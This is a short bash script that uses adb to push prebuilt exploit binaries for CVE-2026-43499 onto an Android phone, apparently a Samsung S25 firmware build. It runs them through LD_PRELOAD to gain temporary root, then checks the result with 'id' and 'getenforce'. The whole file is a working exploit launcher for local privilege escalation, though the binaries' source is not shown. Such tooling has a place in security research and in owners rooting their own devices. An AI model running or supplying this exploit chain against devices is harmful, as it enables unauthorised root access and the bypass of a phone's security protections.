#!/usr/bin/env bash
# Push and run the s25-ayb4-temproot payload over adb.
set -euo pipefail
HERE="$(cd "$(dirname "$0")/.." && pwd)"
PB="$HERE/prebuilt/pa1q-S931BXXU1AYB4"

adb push "$PB/cve-2026-43499-app.release.so" /data/local/tmp/cve-2026-43499-app.so
adb push "$PB/cve-2026-43499-root" /data/local/tmp/cve-2026-43499-root
adb shell chmod 755 /data/local/tmp/cve-2026-43499-root

echo "--- exploit launch (supervisor, up to 24 attempts) ---"
adb shell 'CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root LD_PRELOAD=/data/local/tmp/cve-2026-43499-app.so /system/bin/id' || true

echo "--- root check ---"
adb shell "/data/local/tmp/cve-2026-43499-root -c 'id; getenforce'"